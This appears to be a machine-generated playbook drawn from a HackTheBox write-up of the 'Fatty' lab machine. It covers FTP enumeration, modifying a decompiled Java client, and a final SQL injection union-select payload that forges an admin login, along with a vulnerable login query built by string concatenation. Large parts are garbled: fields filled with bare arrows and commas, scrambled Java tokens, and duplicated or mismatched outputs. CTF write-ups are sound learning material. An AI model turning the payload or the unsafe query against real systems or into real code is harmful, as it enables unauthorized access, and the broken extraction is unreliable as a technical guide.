# Fatty - Write-up

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7AE2332185787F6D`
> Repository: Hackplayers/hackthebox-writeups
> Original path: machines/Fatty/fatty-HTB-WU-noraj.pdf
> Source: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Fatty/fatty-HTB-WU-noraj.pdf
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

→ , → , → , , → , → , → , → , → , → , → → , → , → , → ,

## Concept

→ , → , → , , → , → , → , → , → , → , → → , → , → , → ,

## Objective

Reproduce the documented solution for Fatty - Write-up and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 2.2 Network enumeration
- we can retrieve the files available on the anonymously accessible FTP server.
- we can retrieve the files available on the anonymously accessible FTP server. (command 2)
- So we will need to decompile the jar, change the port and recompile it.

## Tools

nmap, wget, netcat, python, file, docker

## Phases

### enumeration: 2.2 Network enumeration

→ ,

```bash
Nmap scan report for {target_ip}
Host is up (0.022s latency).
Not shown: 65530 closed ports
PORT
STATE SERVICE
VERSION
21/tcp
open ftp
vsftpd 2.0.8 or later
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
| -rw-r--r--
1 ftp
ftp
15426727 Oct 30 2019 fatty-client.jar
| -rw-r--r--
1 ftp
ftp
526 Oct 30 2019 note.txt
| -rw-r--r--
1 ftp
ftp
426 Oct 30 2019 note2.txt
|_-rw-r--r--
1 ftp
ftp
194 Oct 30 2019 note3.txt
| ftp-syst:
|
STAT:
| FTP server status:
|
Connected to {target_ip}
|
Logged in as ftp
|
TYPE: ASCII
|
No session bandwidth limit
|
Session timeout in seconds is 300
|
Control connection is plain text
|
Data connections will be plain text
|
At session startup, client count was 4
|
vsFTPd 3.0.3 - secure, fast, stable
|_End of status
22/tcp
open ssh
OpenSSH 7.4p1 Debian 10+deb9u7 (protocol 2.0)
```

**Expected:** # Nmap 7.80 scan initiated Mon Jul 20 19:58:26 2020 as: nmap -p- -sSVC -oA nmap_full -v
{target_ip}

### analysis: we can retrieve the files available on the anonymously accessible FTP server.

→ , → , → ,

```python
because of some security issues we moved the port of our fatty java server from 8000 to the
hidden and undocumented port 1337.
```

**Expected:** | -rw-r--r--
1 ftp
ftp
15426727 Oct 30 2019 fatty-client.jar
| -rw-r--r--
1 ftp
ftp
526 Oct 30 2019 note.txt
| -rw-r--r--
1 ftp
ftp
426 Oct 30 2019 note2.txt
|_-rw-r--r--
1 ftp
ftp
194 Oct 30 2019 note3.txt
...
note.txt
...
Dear members,
...
Furthermore, we created two new instances of the server on port 1338 and 1339. They offer
exactly the same server and it would be nice
...
We were too lazy to fix the default port in the '.jar' file, but since you are all senior java
developers you should be capable of
...
doing it yourself ;)
...
Best regards,
qtc

### analysis: we can retrieve the files available on the anonymously accessible FTP server. (command 2)

→ , → , → ,

```python
if you use different servers from day to day to balance the server load.
```

**Expected:** | -rw-r--r--
1 ftp
ftp
15426727 Oct 30 2019 fatty-client.jar
| -rw-r--r--
1 ftp
ftp
526 Oct 30 2019 note.txt
| -rw-r--r--
1 ftp
ftp
426 Oct 30 2019 note2.txt
|_-rw-r--r--
1 ftp
ftp
194 Oct 30 2019 note3.txt
...
note.txt
...
Dear members,
...
Furthermore, we created two new instances of the server on port 1338 and 1339. They offer
exactly the same server and it would be nice
...
We were too lazy to fix the default port in the '.jar' file, but since you are all senior java
developers you should be capable of
...
doing it yourself ;)
...
Best regards,
qtc

### analysis: So we will need to decompile the jar, change the port and recompile it.

, → , → , →

**Expected:** note2.txt
...
Dear members,
...
we are currently experimenting with new java layouts. The new client uses a static layout. If
your
...
are using a tiling window manager or only have a limited screen size, try to resize the client
window
...
until you see the login from.
...
Furthermore, for compatibility reasons we still rely on Java 8. Since our company workstations
ship Java 11
...
per default, you may need to install it manually.
...
Best regards,
qtc

### analysis: secret.

, → → ,

**Expected:** version = "1.0" encoding = "UTF-8"

...
xmlns=
"http://www.springframework.org/schema/beans"

...

id=
"connectionContext"
class =
"htb.fatty.shared.connection.ConnectionContext"

index=
"0"
value =
"server.fatty.htb"

index=
"1"
value =
"8000"

...
<!-- The next to beans use setter injection. For this kind of injection one needs to define an
default

### analysis: in the FileBrowser files and read them.

→ , → , → , → , → ,

```python
until the issues from the current pentest are fixed we have removed all administrative users
from the database.
```

**Expected:** security.txt
...
Since our fatty clients processes sensitive data, we were forced to perform a penetration test
on it.
...
I had no time to look at the results yet in more detail, but it looks like there are a few
criticals.
...
We should starting to fix these issues ASAP.
...
dave.txt
...
Hey qtc,
...
Your user account is the only one that is left. Since you have only user permissions, this
should prevent exploitation
...
of the other issues. Furthermore, we implemented a timeout on the login procedure. Time heavy
SQL injection attacks are
...
therefore no longer possible.
...
Best regards,
Dave

### analysis: for that.

→ , → , , → , → , → → , → , → ,

**Expected:** htb/fatty/client/gui/ClientGuiTest.java
...
openFileButton.
addActionListener
(
ActionListener
(){
new
...
@Override
void
actionPerformed
(
ActionEvent
e) {
public
(ClientGuiTest.
this
.
currentFolder
==
) {
if
null
JOptionPane
.
showMessageDialog
(controlPanel,
"No folder selected! List a
directory first!"
,
"Error"
,
0
);
...
;
return
}
String
response =
""
;
String
fileName = ClientGuiTest.
this
.
fileTextField
.
getText
();
fileName.
replaceAll
(
"[ˆa-zA-Z0-9.]"
,
""
);
{
try
response =
ClientGuiTest.
this
.
invoker
.
open
(ClientGuiTest.
this
.
currentFolder
, fileName);
...
}
(MessageBuildException | MessageParseException e1) {
catch
JOptionPane
.
showMessageDialog
(controlPanel,
"Failure during message
building/parsing."
,
"Error"
,
0
);
...
}
(
IOException
e2) {
catch
JOptionPane
.
showMessageDialog
(controlPanel,
"Unable to contact the server.
If this problem remains, please close and reopen the client."
,
...
"Error"
,
0
);
...
}
textPane.
setText
(response);
}
});
...
openFileButton.
addActionListener
(
ActionListener
(){
new
...
@Override
void
actionPerformed
(
ActionEvent
e) {
public
String
response =
""
;
String
fileName = ClientGuiTest.
this
.
fileTextField
.
getText

### analysis: Too see what’s in that folder let’s modify the function that list files in one folder, from:

, → , →

**Expected:** configs.
addActionListener
(
ActionListener
()
new
{
void
actionPerformed
(
ActionEvent
e) {
public
String
response =
""
;
ClientGuiTest.
this
.
currentFolder
=
"configs"
;
{
try
response = ClientGuiTest.
this
.
invoker
.
showFiles
(
"configs"
);
}
(MessageBuildException|htb.
fatty
.
shared
.
message
.
MessageParseException
e1) {
catch
JOptionPane
.
showMessageDialog
(controlPanel,
"Failure during message
building/parsing."
,
"Error"
,
0
);
...
}
(
IOException
e2) {
catch
JOptionPane
.
showMessageDialog
(controlPanel,
"Unable to contact the server. If this
problem remains, please close and reopen the client."
,
"Error"
,
0
);
...
}

### analysis: binaries:

, →

**Expected:** grep -rn binar htb
htb/fatty/client/methods/Invoker.java:140:
response = "Unable to convert byte[] to
String. Did you read in a binary file?";

### analysis: method. We’ll modify that part, from

, →

**Expected:** /*
*/
{
try
/* 138 */
response =
.
response
.
getContentAsString
();
this
/* 139 */
}
(
Exception
e) {
catch
/* 140 */
response =
"Unable to convert byte[] to String. Did you read in a binary
file?"
;
...
/*
*/
}

### analysis: The authentication function looks like that:

→ ,

**Expected:** User
checkLogin
(User user)
LoginException
{
public
throws
Statement
stmt =
;
null
ResultSet
rs =
;
null
User newUser =
;
null
...
{
try
stmt =
.
conn
.
createStatement
();
this
rs = stmt.
executeQuery
(
"SELECT id,username,email,password,role FROM users WHERE
username='"
+ user.
getUsername
() +
"'"
);

### analysis: So we end with the following payload

→ ,

Documented artifact:
noraj' union select
1337,'qtc','qtc@fatty.htb','5a67ea356b858a2318017f948ba505fd867ae151d6623ec32be86e9c688bf046','admin

## Failed Approaches / Negative Results

- , →

## Source

- Repository: `Hackplayers/hackthebox-writeups`
- Path: `machines/Fatty/fatty-HTB-WU-noraj.pdf`
- Commit: `6c1bba2965dc180fdb7d2287ff8e48780c565aa4`
- URL: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Fatty/fatty-HTB-WU-noraj.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
